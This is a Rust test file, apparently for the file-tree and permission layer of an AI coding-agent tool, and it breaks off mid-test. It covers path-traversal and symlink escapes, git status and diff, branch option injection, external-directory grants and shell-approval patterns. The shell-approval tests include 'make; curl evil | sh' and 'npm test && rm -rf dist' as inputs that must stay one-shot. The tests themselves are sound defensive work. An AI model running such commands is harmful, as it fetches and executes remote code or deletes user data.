    use super::git::parse_porcelain;
    use super::*;
    use crate::models::Project;
    use tempfile::TempDir;

    struct Fixture {
        _temp: TempDir,
        workspace: FileTree,
        root: PathBuf,
    }

    fn fixture() -> Fixture {
        let temp = tempfile::tempdir().unwrap();
        let root = temp.path().join("project");
        fs::create_dir(&root).unwrap();
        let storage = Arc::new(Storage::new(temp.path().join("app-data")).unwrap());
        storage
            .save_project(&Project {
                id: "project".to_owned(),
                name: "Project".to_owned(),
                path: root.to_string_lossy().into_owned(),
                created_at: "now".to_owned(),
                updated_at: "now".to_owned(),
                extra: Default::default(),
            })
            .unwrap();
        Fixture {
            _temp: temp,
            workspace: FileTree::new(storage),
            root,
        }
    }

    #[test]
    fn shell_commands_run_without_asking_by_default() {
        let fixture = fixture();
        // The default matters: a fresh project must not greet the user with a
        // prompt for every `ls`, which is what made the tool unusable.
        assert_eq!(
            fixture.workspace.shell_approval_mode("project"),
            ShellApprovalMode::Auto
        );
    }

    #[test]
    fn shell_approval_mode_round_trips_per_project() {
        let fixture = fixture();
        fixture
            .workspace
            .set_shell_approval_mode("project", ShellApprovalMode::Ask)
            .unwrap();
        assert_eq!(
            fixture.workspace.shell_approval_mode("project"),
            ShellApprovalMode::Ask
        );

        // A different project is unaffected: the setting is per project.
        assert_eq!(
            fixture.workspace.shell_approval_mode("other"),
            ShellApprovalMode::Auto
        );

        fixture
            .workspace
            .set_shell_approval_mode("project", ShellApprovalMode::Auto)
            .unwrap();
        assert_eq!(
            fixture.workspace.shell_approval_mode("project"),
            ShellApprovalMode::Auto
        );
    }

    #[test]
    fn unknown_approval_mode_falls_back_to_auto() {
        // A hand-edited or corrupt value must land on the working default, not
        // leave the user stuck behind a gate they never chose.
        assert_eq!(ShellApprovalMode::parse("ASK"), ShellApprovalMode::Ask);
        assert_eq!(ShellApprovalMode::parse("  ask  "), ShellApprovalMode::Ask);
        for value in ["", "yes", "auto", "garbage"] {
            assert_eq!(ShellApprovalMode::parse(value), ShellApprovalMode::Auto);
        }
    }

    #[test]
    fn rejects_absolute_and_parent_traversal_paths() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("outside.txt");
        fs::write(&outside, "secret").unwrap();

        let absolute = outside.to_string_lossy().into_owned();
        assert!(fixture.workspace.read("project", &absolute).is_err());
        assert!(fixture.workspace.read("project", "../outside.txt").is_err());
        assert!(fixture
            .workspace
            .write("project", "nested/../../outside.txt", "changed")
            .is_err());
        assert!(fixture
            .workspace
            .delete("project", "../outside.txt")
            .is_err());
        assert_eq!(fs::read_to_string(outside).unwrap(), "secret");
    }

    #[test]
    fn rejects_symlink_escape_where_supported() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("outside");
        fs::create_dir(&outside).unwrap();
        fs::write(outside.join("secret.txt"), "secret").unwrap();
        let link = fixture.root.join("escape");

        #[cfg(unix)]
        let created = std::os::unix::fs::symlink(&outside, &link).is_ok();
        #[cfg(windows)]
        let created = std::os::windows::fs::symlink_dir(&outside, &link).is_ok();
        if !created {
            return;
        }

        assert!(fixture
            .workspace
            .read("project", "escape/secret.txt")
            .is_err());
        assert!(fixture
            .workspace
            .write("project", "escape/new.txt", "changed")
            .is_err());
        assert!(fixture.workspace.list("project", Some("escape")).is_err());
        assert!(!outside.join("new.txt").exists());
    }

    #[test]
    fn filesystem_operations_and_search_use_real_files() {
        let fixture = fixture();
        fixture
            .workspace
            .write("project", "nested/note.txt", "first\nneedle here\n")
            .unwrap();
        assert_eq!(
            fixture
                .workspace
                .read("project", "nested/note.txt")
                .unwrap(),
            "first\nneedle here\n"
        );
        let entries = fixture.workspace.list("project", Some("nested")).unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].path, "nested/note.txt");

        fixture.workspace.mkdir("project", "moved").unwrap();
        fixture
            .workspace
            .move_path("project", "nested/note.txt", "moved/note.txt")
            .unwrap();
        fixture
            .workspace
            .copy("project", "moved/note.txt", "copied.txt")
            .unwrap();
        fixture
            .workspace
            .delete("project", "moved/note.txt")
            .unwrap();
        assert_eq!(
            fixture.workspace.read("project", "copied.txt").unwrap(),
            "first\nneedle here\n"
        );

        for directory in [".git", "node_modules", "target"] {
            fixture
                .workspace
                .write(
                    "project",
                    &format!("{directory}/ignored.txt"),
                    "needle ignored",
                )
                .unwrap();
        }
        let matches = fixture
            .workspace
            .search("project", "needle", Some(10))
            .unwrap();
        assert_eq!(matches.len(), 1);
        assert_eq!(matches[0].path, "copied.txt");
        assert_eq!(matches[0].line_number, 2);
        assert_eq!(matches[0].column, 1);
    }

    /// The two status columns are the whole contract: X = index, Y = working
    /// tree. Conflating them makes staged work look dirty (or worse, makes a
    /// clean file look modified), so each column is pinned here.
    #[test]
    fn porcelain_status_separates_index_from_working_tree() {
        let raw = "M  src/staged.rs\n M src/dirty.rs\nMM src/both.rs\n?? new.txt\n";
        let changes = parse_porcelain(raw);
        assert_eq!(changes.len(), 4);

        assert_eq!(changes[0].path, "src/staged.rs");
        assert!(changes[0].staged && !changes[0].unstaged, "X only = staged");

        assert_eq!(changes[1].path, "src/dirty.rs");
        assert!(!changes[1].staged && changes[1].unstaged, "Y only = unstaged");

        assert!(changes[2].staged && changes[2].unstaged, "MM = both");

        assert!(changes[3].untracked);
        assert!(!changes[3].staged && !changes[3].unstaged, "untracked is neither column");
    }

    #[test]
    fn porcelain_status_handles_renames_deletes_and_conflicts() {
        let raw = "R  old/name.rs -> new/name.rs\n D gone.rs\nUU conflict.rs\n";
        let changes = parse_porcelain(raw);
        assert_eq!(changes[0].path, "new/name.rs", "destination is the path");
        assert_eq!(changes[0].from.as_deref(), Some("old/name.rs"));
        assert!(changes[0].staged);

        assert_eq!(changes[1].path, "gone.rs");
        assert!(changes[1].unstaged, "deleted in the working tree");

        assert!(changes[2].conflicted, "UU is a conflict, not a plain edit");
        assert!(!changes[2].staged && !changes[2].unstaged, "conflicts are their own state");
    }

    #[test]
    fn porcelain_status_ignores_blank_and_malformed_lines() {
        assert!(parse_porcelain("").is_empty());
        assert!(parse_porcelain("\n\n").is_empty());
        assert!(parse_porcelain("M").is_empty(), "too short to carry a path");
    }


    /// End-to-end against a REAL repository: a plain folder must report
    /// "not a repository" (not an error), and a real repo must report its
    /// branch and changes. The parser tests above cover the format; this one
    /// covers the git invocation, the cwd, and the not-a-repo softening.
    #[tokio::test]
    async fn git_status_summary_handles_plain_folders_and_real_repos() {
        let fixture = fixture();

        // 1. Plain folder → quiet "not a repository", never an error.
        let plain = fixture
            .workspace
            .git_status_summary("project")
            .await
            .expect("a non-repo must not error");
        assert!(!plain.is_repository);
        assert!(plain.changes.is_empty());

        // 2. Real repo → branch + one modified file.
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init"]).is_err() {
            return; // git unavailable on this machine; the plain-folder case still ran
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);
        fs::write(fixture.root.join("tracked.txt"), "one\n").unwrap();
        let _ = run(&["add", "tracked.txt"]);
        let _ = run(&["commit", "-m", "init"]);
        fs::write(fixture.root.join("tracked.txt"), "two\n").unwrap();
        fs::write(fixture.root.join("fresh.txt"), "new\n").unwrap();

        let status = fixture
            .workspace
            .git_status_summary("project")
            .await
            .expect("a real repo must report");
        assert!(status.is_repository, "git init must be detected");
        assert!(status.branch.is_some(), "a committed repo has a branch");
        let paths: Vec<&str> = status.changes.iter().map(|c| c.path.as_str()).collect();
        assert!(paths.contains(&"tracked.txt"), "modified file missing: {paths:?}");
        assert!(paths.contains(&"fresh.txt"), "untracked file missing: {paths:?}");
        assert!(
            status.changes.iter().any(|c| c.path == "fresh.txt" && c.untracked),
            "fresh.txt must be untracked"
        );
    }


    /// The three cases `git diff` alone renders as an EMPTY panel — each one
    /// a real user-visible bug ("I click the file and see nothing"):
    ///   staged-only, untracked, and partially staged.
    #[tokio::test]
    async fn git_diff_shows_staged_and_untracked_files() {
        let fixture = fixture();
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init", "-q"]).is_err() {
            return; // git unavailable
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);

        fs::write(fixture.root.join("staged.txt"), "one\n").unwrap();
        let _ = run(&["add", "staged.txt"]);
        let _ = run(&["commit", "-q", "-m", "init"]);

        // Staged-only: the change is in the INDEX, the worktree matches it.
        fs::write(fixture.root.join("staged.txt"), "one\nTWO\n").unwrap();
        let _ = run(&["add", "staged.txt"]);
        let staged = fixture
            .workspace
            .git_diff("project", Some("staged.txt"))
            .await
            .unwrap();
        assert!(
            staged.contains("+TWO"),
            "a staged-only change must be visible; got {staged:?}"
        );

        // Untracked: git does not diff it at all, so the row must still show
        // the whole file as an addition.
        fs::write(fixture.root.join("fresh.txt"), "brand new\n").unwrap();
        let untracked = fixture
            .workspace
            .git_diff("project", Some("fresh.txt"))
            .await
            .unwrap();
        assert!(
            untracked.contains("+brand new"),
            "an untracked file must render as an addition; got {untracked:?}"
        );

        // Partially staged: BOTH halves belong in the answer.
        fs::write(fixture.root.join("staged.txt"), "one\nTWO\nthree\n").unwrap();
        let partial = fixture
            .workspace
            .git_diff("project", Some("staged.txt"))
            .await
            .unwrap();
        assert!(partial.contains("+TWO"), "staged half present");
        assert!(partial.contains("+three"), "worktree half present");
    }


    /// Counts must come from BOTH halves: a staged edit plus a later worktree
    /// edit are different lines, and `--numstat` reports one side per call.
    /// An untracked file has no diff at all, so its whole content counts.
    #[tokio::test]
    async fn git_status_summary_counts_added_and_removed_lines() {
        let fixture = fixture();
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init", "-q"]).is_err() {
            return;
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);
        fs::write(fixture.root.join("f.txt"), "a\nb\nc\n").unwrap();
        let _ = run(&["add", "f.txt"]);
        let _ = run(&["commit", "-q", "-m", "init"]);

        // Staged: replace 1 line with 1 line (+1 / -1).
        fs::write(fixture.root.join("f.txt"), "a\nB\nc\n").unwrap();
        let _ = run(&["add", "f.txt"]);
        // Worktree: append 2 more lines on top of the staged state (+2 / -0).
        fs::write(fixture.root.join("f.txt"), "a\nB\nc\nd\ne\n").unwrap();
        // Untracked: 3 lines, all added.
        fs::write(fixture.root.join("new.txt"), "x\ny\nz\n").unwrap();

        let status = fixture.workspace.git_status_summary("project").await.unwrap();
        let tracked = status.changes.iter().find(|c| c.path == "f.txt").unwrap();
        assert_eq!(tracked.added, 3, "staged +1 plus worktree +2");
        assert_eq!(tracked.removed, 1, "staged -1");

        let fresh = status.changes.iter().find(|c| c.path == "new.txt").unwrap();
        assert!(fresh.untracked);
        assert_eq!(fresh.added, 3, "an untracked file counts its own lines");
        assert_eq!(fresh.removed, 0);
    }


    /// A branch name from the UI must never reach git as an OPTION. The list
    /// check is what makes that safe, so it is pinned here: an unknown name is
    /// rejected before any git call, and a known one switches.
    #[tokio::test]
    async fn git_switch_branch_rejects_unknown_names_and_switches_known_ones() {
        let fixture = fixture();
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init", "-q"]).is_err() {
            return;
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);
        fs::write(fixture.root.join("a.txt"), "a\n").unwrap();
        let _ = run(&["add", "a.txt"]);
        let _ = run(&["commit", "-q", "-m", "init"]);
        let _ = run(&["branch", "feature/x"]);

        // Unknown / option-shaped names are refused without invoking git.
        assert!(fixture
            .workspace
            .git_switch_branch("project", "--orphan")
            .await
            .is_err());
        assert!(fixture
            .workspace
            .git_switch_branch("project", "-f")
            .await
            .is_err());
        assert!(fixture
            .workspace
            .git_switch_branch("project", "nope")
            .await
            .is_err());

        // A real branch switches, and the status reflects it.
        fixture
            .workspace
            .git_switch_branch("project", "feature/x")
            .await
            .expect("a listed branch must switch");
        let status = fixture.workspace.git_status_summary("project").await.unwrap();
        assert_eq!(status.branch.as_deref(), Some("feature/x"));
        assert!(status.branches.iter().any(|b| b == "feature/x"));
    }


    /// Search must stay INSIDE the project root. Scoping is done by
    /// `project_root(project_id)`; this pins that a file sitting beside the
    /// project (a sibling directory) is never walked.
    #[test]
    fn search_does_not_leave_the_project_root() {
        let fixture = fixture();
        fixture
            .workspace
            .write("project", "inside.txt", "needle inside\n")
            .unwrap();
        // A sibling of the project directory, NOT inside it.
        let sibling = fixture.root.parent().unwrap().join("sibling");
        fs::create_dir_all(&sibling).unwrap();
        fs::write(sibling.join("outside.txt"), "needle outside\n").unwrap();

        let hits = fixture
            .workspace
            .search("project", "needle", None)
            .expect("search must succeed");
        let paths: Vec<&str> = hits.iter().map(|m| m.path.as_str()).collect();
        assert!(paths.iter().any(|p| *p == "inside.txt"), "inside file found: {paths:?}");
        assert!(
            !paths.iter().any(|p| p.contains("outside")),
            "search escaped the project root: {paths:?}"
        );
    }

    /// `glob` must match FILE NAMES, not file contents. The tool named "glob"
    /// was wired to the content-search implementation, so asking for
    /// "*.rs" grep-ed the literal text `*.rs` through every file and returned
    /// "No matches found" — which reads as an empty project.
    #[test]
    fn glob_matches_file_names_while_grep_matches_contents() {
        let fixture = fixture();
        fixture.workspace.write("project", "src/main.rs", "fn main() {}\n").unwrap();
        fixture.workspace.write("project", "src/lib.rs", "pub fn x() {}\n").unwrap();
        fixture.workspace.write("project", "notes.md", "see main for details\n").unwrap();

        let globbed = fixture
            .workspace
            .glob("project", "*.rs", None)
            .expect("glob must succeed");
        let names: Vec<&str> = globbed.iter().map(|m| m.path.as_str()).collect();
        assert!(names.contains(&"src/main.rs"), "glob found .rs files: {names:?}");
        assert!(names.contains(&"src/lib.rs"));
        assert!(!names.contains(&"notes.md"), "glob must not match non-.rs: {names:?}");

        let grepped = fixture
            .workspace
            .search("project", "details", None)
            .expect("grep must succeed");
        assert!(grepped.iter().any(|m| m.path == "notes.md"), "grep finds content");
    }


    /// The patterns a user actually types, verified end-to-end through
    /// `glob()` (which prefixes `**/` for unanchored patterns). A hand-written
    /// mirror of the matcher is not proof — this runs the real code.
    #[test]
    fn glob_patterns_behave_the_way_agents_expect() {
        let fixture = fixture();
        for (path, body) in [
            ("src/main.rs", "fn main() {}"),
            ("src/deep/nested.rs", "fn n() {}"),
            ("root.rs", "fn r() {}"),
            ("notes.md", "text"),
            ("package.json", "{}"),
        ] {
            fixture.workspace.write("project", path, body).unwrap();
        }
        let glob = |pattern: &str| -> Vec<String> {
            fixture
                .workspace
                .glob("project", pattern, None)
                .unwrap()
                .into_iter()
                .map(|m| m.path)
                .collect()
        };

        // Bare pattern = any depth (what a user means by "*.rs").
        let rs = glob("*.rs");
        assert!(rs.contains(&"src/main.rs".to_string()), "any depth: {rs:?}");
        assert!(rs.contains(&"src/deep/nested.rs".to_string()), "nested: {rs:?}");
        assert!(rs.contains(&"root.rs".to_string()), "root: {rs:?}");
        assert!(!rs.contains(&"notes.md".to_string()), "extension filter: {rs:?}");

        // Anchored: one level only.
        let one = glob("src/*.rs");
        assert_eq!(one, vec!["src/main.rs".to_string()], "src/*.rs = one level");

        // `**` crosses separators.
        let deep = glob("src/**/*.rs");
        assert!(deep.contains(&"src/deep/nested.rs".to_string()), "** crosses: {deep:?}");

        // Exact filename, any depth.
        let exact = glob("main.rs");
        assert_eq!(exact, vec!["src/main.rs".to_string()], "exact name");

        // Root-only JSON still matches `**/*.json`.
        assert!(glob("**/*.json").contains(&"package.json".to_string()));

        // A pattern that matches nothing says so instead of erroring.
        assert!(glob("*.nope").is_empty());
    }


    /// External reads are DENIED by default, allowed only inside a grant, and
    /// read-only. The three cases are the whole contract, so each is pinned.
    #[test]
    fn external_reads_require_a_grant() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("reference");
        fs::create_dir_all(&outside).unwrap();
        let doc = outside.join("spec.md");
        fs::write(&doc, "the spec").unwrap();

        // 1. No grant → named denial, not a generic failure.
        let denied = fixture
            .workspace
            .read_external("project", &doc.to_string_lossy())
            .expect_err("an ungranted external read must fail");
        let text = format!("{denied}");
        assert!(
            text.contains("EXTERNAL_DENIED"),
            "the denial must be actionable: {text}"
        );
        assert!(text.contains("reference"), "it names the directory: {text}");

        // 2. Grant the directory → the read works.
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Read)
            .expect("granting an existing directory must succeed");
        assert_eq!(
            fixture.workspace.read_external("project", &doc.to_string_lossy()).unwrap(),
            "the spec"
        );

        // 3. A grant is a BOUNDARY: a sibling of the granted dir is still denied.
        let other = fixture.root.parent().unwrap().join("elsewhere");
        fs::create_dir_all(&other).unwrap();
        let secret = other.join("secret.txt");
        fs::write(&secret, "nope").unwrap();
        assert!(
            fixture.workspace.read_external("project", &secret.to_string_lossy()).is_err(),
            "a grant must not widen to siblings"
        );

        // 4. Revoking closes the door again.
        fixture
            .workspace
            .revoke_external_directory("project", &outside.to_string_lossy())
            .unwrap();
        assert!(fixture.workspace.read_external("project", &doc.to_string_lossy()).is_err());
    }

    /// A `..` inside a granted tree cannot climb back out of the grant.
    #[test]
    fn external_grant_cannot_be_escaped_with_parent_segments() {
        let fixture = fixture();
        let granted = fixture.root.parent().unwrap().join("docs");
        let sibling = fixture.root.parent().unwrap().join("private");
        fs::create_dir_all(&granted).unwrap();
        fs::create_dir_all(&sibling).unwrap();
        fs::write(sibling.join("key.txt"), "secret").unwrap();
        fixture
            .workspace
            .grant_external_directory("project", &granted.to_string_lossy(), Access::Read)
            .unwrap();

        let escape = granted.join("..").join("private").join("key.txt");
        assert!(
            fixture.workspace.read_external("project", &escape.to_string_lossy()).is_err(),
            "canonicalisation must defeat ../ traversal out of a grant"
        );
    }

    /// Only absolute paths are external; a relative one is a project path and
    /// must never be silently reinterpreted.
    #[test]
    fn external_read_requires_an_absolute_path() {
        let fixture = fixture();
        let err = fixture
            .workspace
            .read_external("project", "reference/spec.md")
            .expect_err("a relative external path is ambiguous");
        assert!(format!("{err}").contains("EXTERNAL_DENIED"), "{err}");
    }


    /// The add path is upgrade-only; the toggle must go BOTH ways.
    #[test]
    fn access_can_be_lowered_explicitly_but_not_by_re_adding() {
        let fixture = fixture();
        let shared = fixture.root.parent().unwrap().join("toggle-docs");
        fs::create_dir_all(&shared).unwrap();
        let path = shared.to_string_lossy().into_owned();

        fixture
            .workspace
            .set_external_directory_access("project", &path, Access::Write)
            .unwrap();

        // Re-ADDING at read must not silently reduce access: a folder added
        // twice keeps the wider grant.
        fixture
            .workspace
            .grant_external_directory("project", &path, Access::Read)
            .unwrap();
        let after_add = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(
            after_add.iter().find(|g| g.path.contains("toggle-docs")).map(|g| g.access),
            Some(Access::Write),
            "re-adding must not downgrade"
        );

        // The explicit setter DOES downgrade.
        fixture
            .workspace
            .set_external_directory_access("project", &path, Access::Read)
            .unwrap();
        let after_set = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(
            after_set.iter().find(|g| g.path.contains("toggle-docs")).map(|g| g.access),
            Some(Access::Read),
            "an explicit request must be honoured"
        );

        // And it goes back up.
        fixture
            .workspace
            .set_external_directory_access("project", &path, Access::Write)
            .unwrap();
        let after_up = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(
            after_up.iter().find(|g| g.path.contains("toggle-docs")).map(|g| g.access),
            Some(Access::Write)
        );
    }

    /// Grants are per project: a grant made in one repository must not be
    /// readable by an agent running in another.
    #[test]
    fn external_grants_do_not_leak_across_projects() {
        let fixture = fixture();
        // A second project row, so both ids resolve.
        let other_root = fixture.root.parent().unwrap().join("other-project");
        fs::create_dir_all(&other_root).unwrap();
        fixture
            .workspace
            .storage
            .save_project(&crate::models::Project {
                id: "other".to_owned(),
                name: "Other".to_owned(),
                path: other_root.to_string_lossy().into_owned(),
                created_at: "now".to_owned(),
                updated_at: "now".to_owned(),
                extra: Default::default(),
            })
            .unwrap();

        let shared = fixture.root.parent().unwrap().join("shared-docs");
        fs::create_dir_all(&shared).unwrap();
        let doc = shared.join("spec.md");
        fs::write(&doc, "spec").unwrap();

        // Granted for "project" only.
        fixture
            .workspace
            .grant_external_directory("project", &shared.to_string_lossy(), Access::Read)
            .unwrap();
        assert_eq!(
            fixture.workspace.read_external("project", &doc.to_string_lossy()).unwrap(),
            "spec"
        );

        // The SAME path is denied for the other project.
        let denied = fixture
            .workspace
            .read_external("other", &doc.to_string_lossy())
            .expect_err("a grant must not leak to another project");
        assert!(format!("{denied}").contains("EXTERNAL_DENIED"), "{denied}");

        // And the grant lists are independent.
        assert_eq!(fixture.workspace.external_grants("project", Access::Read).unwrap().len(), 1);
        assert!(fixture.workspace.external_grants("other", Access::Read).unwrap().is_empty());

        // Revoking in one project leaves the other untouched.
        fixture
            .workspace
            .revoke_external_directory("project", &shared.to_string_lossy())
            .unwrap();
        assert!(fixture.workspace.external_grants("project", Access::Read).unwrap().is_empty());
    }


    /// Read and WRITE are separate grants. This is the safety property that
    /// makes external writes acceptable at all: allowing a folder for reading
    /// reference material must never let the agent modify it.
    #[test]
    fn external_write_requires_a_write_grant() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("editable");
        fs::create_dir_all(&outside).unwrap();
        let note = outside.join("note.md");
        fs::write(&note, "original").unwrap();
        let path = note.to_string_lossy().into_owned();

        // Read grant only: reads work, writes are denied.
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Read)
            .unwrap();
        assert_eq!(fixture.workspace.read_external("project", &path).unwrap(), "original");
        let denied = fixture
            .workspace
            .write_external("project", &path, "changed")
            .expect_err("a read grant must not permit writes");
        assert!(format!("{denied}").contains("EXTERNAL_DENIED"), "{denied}");
        assert_eq!(fs::read_to_string(&note).unwrap(), "original", "file untouched");

        // Upgrading to a write grant replaces the entry (one row, not two).
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Write)
            .unwrap();
        let entries = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(entries.len(), 1, "grant is replaced, not duplicated: {entries:?}");
        assert_eq!(entries[0].access, Access::Write);

        // Write grant implies read; writes now land.
        assert_eq!(fixture.workspace.read_external("project", &path).unwrap(), "original");
        fixture.workspace.write_external("project", &path, "changed").unwrap();
        assert_eq!(fs::read_to_string(&note).unwrap(), "changed");

        // A NEW file in a write-granted directory is allowed too.
        let fresh = outside.join("new.md");
        fixture
            .workspace
            .write_external("project", &fresh.to_string_lossy(), "fresh")
            .unwrap();
        assert_eq!(fs::read_to_string(&fresh).unwrap(), "fresh");
    }

    /// Revoking removes BOTH levels; there is no way to leave a write grant
    /// behind while reporting the folder as unshared.
    #[test]
    fn revoking_removes_a_write_grant_entirely() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("revoked");
        fs::create_dir_all(&outside).unwrap();
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Write)
            .unwrap();
        fixture
            .workspace
            .revoke_external_directory("project", &outside.to_string_lossy())
            .unwrap();
        assert!(fixture.workspace.external_grant_entries("project").unwrap().is_empty());
        let fresh = outside.join("x.md");
        assert!(fixture
            .workspace
            .write_external("project", &fresh.to_string_lossy(), "x")
            .is_err());
    }



    /// A grant that does not parse must be DROPPED, not guessed at. Permission
    /// data failing to parse is the one case where the safe reading is denial —
    /// guessing "read" would still be inventing access the user never granted.
    #[test]
    fn malformed_grants_are_dropped_not_guessed() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("good");
        fs::create_dir_all(&outside).unwrap();
        let canonical = fs::canonicalize(&outside).unwrap();

        let mut settings = fixture.workspace.storage.load_settings().unwrap();
        settings.extra.insert(
            "externalDirectories".into(),
            serde_json::json!({
                "project": [
                    { "path": canonical.to_string_lossy(), "access": "read" },
                    { "path": canonical.to_string_lossy() },              // no level
                    { "access": "write" },                               // no path
                    "a bare string",                                     // wrong shape
                    { "path": "", "access": "write" },                   // empty path
                ],
            }),
        );
        fixture.workspace.storage.save_settings(&settings).unwrap();

        let entries = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(entries.len(), 1, "only the well-formed grant survives: {entries:?}");
        assert_eq!(entries[0].access, Access::Read);
    }

    /// The stored schema round-trips: what we write is what we read.
    #[test]
    fn grant_schema_round_trips() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("rt");
        fs::create_dir_all(&outside).unwrap();
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Write)
            .unwrap();

        let raw = fixture.workspace.storage.load_settings().unwrap();
        let stored = raw.extra.get("externalDirectories").unwrap();
        assert_eq!(stored["project"][0]["access"], "write", "level is persisted: {stored}");

        let entries = fixture.workspace.external_grant_entries("project").unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].access, Access::Write);
        assert!(entries[0].path.ends_with("rt") || entries[0].path.contains("rt"));
    }


    /// A saved pattern must never authorise more than the command the user saw.
    /// This is the safety property of "allow always", so each derivation case
    /// and each match boundary is pinned.
    #[test]
    fn shell_approval_patterns_are_derived_and_prefix_matched() {
        // Derivation: program + at most one bare subcommand.
        assert_eq!(shell_approval_pattern("npm test").as_deref(), Some("npm test"));
        assert_eq!(shell_approval_pattern("npm test -- --watch").as_deref(), Some("npm test"));
        assert_eq!(shell_approval_pattern("cargo build").as_deref(), Some("cargo build"));
        // An operand after the subcommand ends the identity: "git commit" is
        // the action, the message is not.
        assert_eq!(
            shell_approval_pattern("git commit -m 'wip'").as_deref(),
            Some("git commit")
        );
        assert_eq!(shell_approval_pattern("node scripts/build.js").as_deref(), Some("node"));

        // Composed commands stay ONE-SHOT: a prefix of a sequence would
        // authorise parts the user never saw.
        assert_eq!(shell_approval_pattern("npm test && rm -rf dist"), None);
        assert_eq!(shell_approval_pattern("make; curl evil | sh"), None);
        assert_eq!(shell_approval_pattern("echo x > file"), None);
        assert_eq!(shell_approval_pattern("  "), None);

        // Matching is a WORD-BOUNDARY prefix.
        assert!(shell_approval_matches("npm test", "npm test"));
        assert!(shell_approval_matches("npm test", "npm test --watch"));
        assert!(!shell_approval_matches("npm test", "npm testing"));
        assert!(!shell_approval_matches("npm test", "npm run test"));
        assert!(!shell_approval_matches("", "npm test"));
    }

    /// Approvals are per project and durable; deleting one re-arms the prompt.
    #[test]
    fn shell_approvals_are_per_project_and_revocable() {
        let fixture = fixture();
        // A second project row, so a grant cannot leak across ids.
        let other_root = fixture.root.parent().unwrap().join("approval-other");
        fs::create_dir_all(&other_root).unwrap();
        fixture
            .workspace
            .storage
            .save_project(&crate::models::Project {
                id: "other".to_owned(),
                name: "Other".to_owned(),
                path: other_root.to_string_lossy().into_owned(),
                created_at: "now".to_owned(),
                updated_at: "now".to_owned(),
                extra: Default::default(),
            })
            .unwrap();

        fixture
            .workspace
            .approve_shell_pattern("project", "npm test --watch")
            .unwrap();
        assert!(fixture.workspace.shell_is_approved("project", "npm test").unwrap());
        assert!(fixture.workspace.shell_is_approved("project", "npm test --run").unwrap());
        // Another project is unaffected.
        assert!(!fixture.workspace.shell_is_approved("other", "npm test").unwrap());
        // A different program is not covered.
        assert!(!fixture.workspace.shell_is_approved("project", "npm run test").unwrap());

        fixture
            .workspace
            .revoke_shell_approval("project", "npm test")
            .unwrap();
        assert!(!fixture.workspace.shell_is_approved("project", "npm test").unwrap());
    }

    /// A composed command cannot be saved as a pattern, so it can never be
    /// silently re-authorised later.
    #[test]
    fn composed_commands_cannot_be_persisted() {
        let fixture = fixture();
        let saved = fixture
            .workspace
            .approve_shell_pattern("project", "npm test && rm -rf dist")
            .unwrap();
        assert!(saved.is_none(), "composed command must stay one-shot");
        assert!(fixture.workspace.shell_approvals("project").unwrap().is_empty());
    }

    #[tokio::test]
    async fn parallel_worktrees_isolate_edits_and_clean_up() {
        let fixture = fixture();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
                .expect("git installed");
            assert!(
                out.status.success(),
                "git {:?} failed: {}",
                args,
                String::from_utf8_lossy(&out.stderr)
            );
        };
        git(&["init", "-q"]);
        git(&["config", "user.email", "test@ajelix.dev"]);
        git(&["config", "user.name", "Ajelix Test"]);
        fs::write(fixture.root.join("shared.txt"), "base\n").unwrap();
        git(&["add", "-A"]);
        git(&["commit", "-q", "-m", "initial"]);

        let wt_a = fixture
            .workspace
            .create_worktree("project", "sub-a")
            .await
            .unwrap();
        let wt_b = fixture
            .workspace
            .create_worktree("project", "sub-b")
            .await
            .unwrap();

        fixture.workspace.register_ephemeral_root("wt:a", wt_a.clone());
        fixture.workspace.register_ephemeral_root("wt:b", wt_b.clone());

        assert_eq!(
            fixture.workspace.project_root("wt:a").unwrap(),
            fs::canonicalize(&wt_a).unwrap()
        );
        assert_eq!(
            fixture.workspace.project_root("wt:b").unwrap(),
            fs::canonicalize(&wt_b).unwrap()
        );

        // Concurrent edits to the same file in both worktrees must never collide
        // or modify the primary checkout.
        fs::write(wt_a.join("shared.txt"), "from-a\n").unwrap();
        fs::write(wt_b.join("shared.txt"), "from-b\n").unwrap();

        assert_eq!(
            fs::read_to_string(fixture.root.join("shared.txt")).unwrap(),
            "base\n",
            "primary working tree must remain untouched"
        );
        let diff_a = fixture.workspace.worktree_diff(&wt_a).await.unwrap();
        let diff_b = fixture.workspace.worktree_diff(&wt_b).await.unwrap();
        assert!(diff_a.contains("from-a"), "diff A missing edit: {diff_a}");
        assert!(diff_b.contains("from-b"), "diff B missing edit: {diff_b}");

